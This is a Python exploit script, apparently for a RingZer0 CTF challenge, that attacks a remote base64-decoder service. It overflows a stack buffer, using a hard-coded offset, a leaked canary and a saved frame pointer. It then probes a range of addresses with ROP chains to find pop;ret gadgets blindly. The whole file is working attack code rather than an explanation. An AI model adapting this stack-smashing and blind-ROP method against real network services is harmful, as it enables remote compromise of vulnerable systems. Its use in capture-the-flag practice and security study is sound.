#!/usr/bin/env python3
import base64
import socket
import struct

HOST = "challenges.ringzer0ctf.com"
PORT = 10234
OFF = 520
CANARY = bytes.fromhex("00ab31cca2ee43db")
RBP = 0x00007FFFF81869B0
STOP = 0x400D44
BAD = 0x4141414141414141


def run(chain, timeout=0.22):
    payload = b"A" * OFF + CANARY + struct.pack("<Q", RBP)
    payload += b"".join(struct.pack("<Q", x) for x in chain)
    try:
        s = socket.create_connection((HOST, PORT), timeout=1.0)
        s.settimeout(1.0)
        data = b""
        while b"Please enter your base 64 string:" not in data:
            part = s.recv(4096)
            if not part:
                break
            data += part
        s.sendall(base64.b64encode(payload) + b"\n")
        s.settimeout(timeout)
        out = b""
        while True:
            try:
                part = s.recv(8192)
            except socket.timeout:
                break
            if not part:
                break
            out += part
        s.close()
        return b"Thank you for using remote base64 decoder!" in out, len(out)
    except Exception:
        return False, 0


def main():
    print("baseline", run([STOP], timeout=0.7), flush=True)
    # For an n-pop;ret gadget, chain [addr, BAD*n, STOP] should eventually stop.
    for addr in range(0x400d00, 0x401200):
        hits = []
        for depth in range(1, 8):
            chain = [addr] + [BAD] * depth + [STOP]
            ok, ln = run(chain)
            if ok:
                hits.append(depth)
        if hits:
            print(f"addr={addr:#x} depths={hits}", flush=True)


if __name__ == "__main__":
    main()
